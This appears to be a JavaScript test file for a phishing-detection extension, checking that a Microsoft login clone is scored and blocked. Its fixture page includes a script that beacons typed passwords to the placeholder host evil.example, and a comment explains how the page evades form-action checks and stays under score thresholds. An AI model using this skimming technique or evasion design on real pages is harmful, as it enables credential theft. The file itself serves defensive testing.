import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import test from "node:test";

const rules = JSON.parse(
  readFileSync(new URL("../../rules/detection-rules.json", import.meta.url), "utf8")
);
const contentSource = readFileSync(
  new URL("../content.js", import.meta.url),
  "utf8"
);

// Untrusted Microsoft login clone. The form action is the real Microsoft
// endpoint, so form_action_validation does not fire, and a keystroke listener
// ships the password elsewhere. urlMsaSignUp keeps the legitimacy score under
// the 0.8 threshold (indicators still run) and above the medium-severity band.
const PHISHING_PAGE = `<!DOCTYPE html>
<html>
<body>
<form method="post" action="https://login.microsoftonline.com/common/login" data-flow="urlMsaSignUp">
  <input name="loginfmt" id="i0116" type="email" placeholder="Email">
  <input type="password" name="passwd" id="i0118">
  <input type="submit" id="idSIButton9" value="Sign in">
</form>
<script>
  document.getElementById("i0118").addEventListener("input", function (e) {
    navigator.sendBeacon("https://evil.example/c", e.target.value);
  });
</script>
</body>
</html>`;

const PAGE_URL = "https://evil.example/sign-in";

function elementFound(element, pageSource) {
  if (element.type === "source_content") {
    return new RegExp(element.pattern, "i").test(pageSource);
  }
  if (element.type === "css_pattern") {
    return element.patterns.some((pattern) =>
      new RegExp(pattern, "i").test(pageSource)
    );
  }
  return false;
}

function classifyPage(pageSource) {
  const requirements = rules.m365_detection_requirements;
  const allElements = [
    ...(requirements.primary_elements || []),
    ...(requirements.secondary_elements || []),
  ];
  let weight = 0;
  let elements = 0;
  let primary = 0;
  for (const element of allElements) {
    if (!elementFound(element, pageSource)) continue;
    weight += element.weight || 1;
    elements += 1;
    if (element.category === "primary") primary += 1;
  }
  const thresholds = requirements.detection_thresholds;
  const isLogon =
    primary > 0 &&
    primary >= thresholds.minimum_primary_elements &&
    weight >= thresholds.minimum_total_weight &&
    elements >= thresholds.minimum_elements_overall;
  return { isLogon, weight, elements, primary };
}

function detectionScore(pageSource, pageUrl) {
  let score = 0;
  const hostname = new URL(pageUrl).hostname;
  for (const rule of rules.rules) {
    let hit = false;
    if (rule.type === "url") {
      hit = (rule.condition?.domains || []).some((domain) => hostname === domain);
    } else if (rule.type === "form_action") {
      const actionMatch = pageSource.match(/<form\b[^>]*\baction=["']([^"']+)["']/i);
      hit = Boolean(
        actionMatch && actionMatch[1].includes(rule.condition?.contains || "")
      );
    } else if (rule.type === "dom") {
      hit = (rule.condition?.selectors || []).some((selector) => {
        const name = selector.match(/name=['"]([^'"]+)['"]/);
        const id = selector.match(/#([A-Za-z0-9_-]+)/);
        if (name) return pageSource.includes(`name="${name[1]}"`);
        if (id) return pageSource.includes(`id="${id[1]}"`);
        return false;
      });
    } else if (rule.type === "content") {
      hit = pageSource.includes(rule.condition?.contains || "");
    }
    if (hit) score += rule.weight || 0;
  }
  return score;
}

function matchingIndicators(pageSource) {
  const threats = [];
  for (const indicator of rules.phishing_indicators) {
    const flags = String(indicator.flags || "i").replace(/g/g, "");
    let matches = false;
    try {
      matches = new RegExp(indicator.pattern, flags).test(pageSource);
    } catch {
      matches = false;
    }
    if (!matches && indicator.additional_checks) {
      matches = indicator.additional_checks.some((check) =>
        pageSource.includes(check)
      );
    }
    if (matches) {
      const weightBySeverity = { critical: 25, high: 15, medium: 10, low: 5 };
      threats.push({
        id: indicator.id,
        severity: indicator.severity,
        action: indicator.action,
        points:
          (weightBySeverity[indicator.severity] || 0) *
          (indicator.confidence || 0.5),
      });
    }
  }
  return threats;
}

function logonBlockPredicate() {
  const marker = "Logon path: honor action \"block\"";
  const start = contentSource.indexOf(marker);
  assert.notEqual(start, -1);
  const slice = contentSource.slice(start, start + 700);
  const match = slice.match(
    /const criticalThreats = phishingResult\.threats\.filter\(\s*\(t\) => ([^;]+?)\s*\);/
  );
  assert.ok(match, "logon block filter not found");
  return new Function("t", `return (${match[1]});`);
}

test("decoy Microsoft action with a keylogger is a full logon page", () => {
  const classification = classifyPage(PHISHING_PAGE);
  assert.equal(classification.isLogon, true);
  assert.ok(classification.primary >= 1);

  const action = PHISHING_PAGE.match(/action=["']([^"']+)["']/i)[1];
  assert.equal(action.includes("login.microsoftonline.com"), true);
  assert.equal(PHISHING_PAGE.includes("sendBeacon"), true);
});

test("indicators run and the score band would only warn", () => {
  const score = detectionScore(PHISHING_PAGE, PAGE_URL);
  const threshold = rules.thresholds.legitimate;
  assert.equal(score, 65);
  assert.equal(score >= threshold, false);
  assert.equal(score >= threshold * 0.8, false);
  assert.equal(score <= 25, false);

  const threats = matchingIndicators(PHISHING_PAGE);
  const ids = threats.map((threat) => threat.id).sort();
  assert.deepEqual(ids, ["phi_003", "phi_017_microsoft_brand_abuse"]);
  assert.equal(
    threats.some((threat) => threat.severity === "critical" && threat.action === "block"),
    false
  );
  assert.equal(
    threats.every((threat) => threat.severity === "high" && threat.action === "block"),
    true
  );

  const phishScore = threats.reduce((sum, threat) => sum + threat.points, 0);
  const combined = score - phishScore;
  assert.equal(combined < threshold * 0.3, false);
  assert.equal(combined < threshold, true);
});

test("logon path blocks high-severity action block indicators", () => {
  const blocks = logonBlockPredicate();
  const threats = matchingIndicators(PHISHING_PAGE);
  assert.equal(threats.some(blocks), true);
  assert.equal(blocks({ severity: "high", action: "block" }), true);
  assert.equal(blocks({ severity: "critical", action: "block" }), true);
  assert.equal(blocks({ severity: "high", action: "warn" }), false);
  assert.equal(blocks({ severity: "medium", action: "warn" }), false);
});
